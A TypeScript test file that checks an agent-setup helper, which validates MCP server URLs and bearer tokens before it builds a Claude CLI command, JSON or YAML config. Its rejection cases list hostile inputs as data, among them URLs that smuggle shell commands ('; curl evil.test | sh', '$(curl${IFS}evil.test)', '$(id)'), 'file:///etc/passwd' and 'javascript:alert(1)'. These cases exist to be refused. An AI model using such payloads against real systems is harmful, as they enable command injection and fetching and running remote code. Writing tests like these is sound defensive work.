// SPDX-License-Identifier: AGPL-3.0-or-later

import { describe, expect, it } from "vitest";

import { type SetupForm, agentSetup, plainAddress, plainToken } from "./agent-setup";

const TOKEN = "dra_test-test_test";
const FORMS: SetupForm[] = ["json", "claude", "yaml"];

describe("an agent's setup", () => {
  it("takes the addresses servers have", () => {
    for (const url of [
      "https://notes.example.test/mcp",
      "http://127.0.0.1:47321/mcp",
      "http://[::1]:8080/mcp",
      "https://example.test/my-notes/~ada/mcp",
      "https://example.test/scim/v2/okta",
      "https://example.test/a%20b/mcp",
    ])
      expect(plainAddress(url)).toBe(url);
    // As a browser reads it, a name in any script is plain letters.
    expect(plainAddress("https://nötes.example.test/mcp")).toBe("https://xn--ntes-5qa.example.test/mcp");
  });

  it("refuses anything that isn't plainly an address or a token", () => {
    for (const url of [
      "",
      "notes.example.test/mcp",
      "javascript:alert(1)",
      "file:///etc/passwd",
      "https://ada:secret@example.test/mcp",
      "https://example.test/mcp?x=1",
      "https://example.test/mcp#x",
      "https://example.test/mcp; curl evil.test | sh",
      'https://example.test/mcp" ; id',
      "https://example.test/mcp$(curl${IFS}evil.test)",
      "https://example.test/mcp&calc",
      "https://example.test/mcp'",
      "https://example.test/!!",
      "https://example.test/(id)",
      "https://$(id).example.test/mcp",
    ]) {
      expect(plainAddress(url), url).toBeNull();
      for (const form of FORMS) expect(agentSetup(form, url, TOKEN), url).toBeNull();
    }
    for (const token of ["", 'x"; id; "', "$(id)", "a b", "a\nb", "`id`", "a\\"]) {
      expect(plainToken(token), token).toBeNull();
      for (const form of FORMS) expect(agentSetup(form, "https://example.test/mcp", token), token).toBeNull();
    }
    // What a browser escapes is only text once it has.
    expect(plainAddress("https://example.test/`id`")).toBe("https://example.test/%60id%60");
    // A line break in an address is dropped, as a browser does, never kept.
    expect(plainAddress("https://example.test/mcp\nid")).toBe("https://example.test/mcpid");
  });

  it("is a command with each value quoted, JSON, and YAML", () => {
    const url = "https://notes.example.test/mcp";
    expect(agentSetup("claude", url, TOKEN)).toBe(`claude mcp add --transport http drusite "${url}" --header "Authorization: Bearer ${TOKEN}"`);
    expect(JSON.parse(agentSetup("json", url, TOKEN)!)).toEqual({
      mcpServers: { drusite: { type: "streamable-http", url, headers: { Authorization: `Bearer ${TOKEN}` } } },
    });
    expect(agentSetup("yaml", url, TOKEN)).toBe(`mcp_servers:\n  drusite:\n    url: "${url}"\n    headers:\n      Authorization: "Bearer ${TOKEN}"`);
  });
});
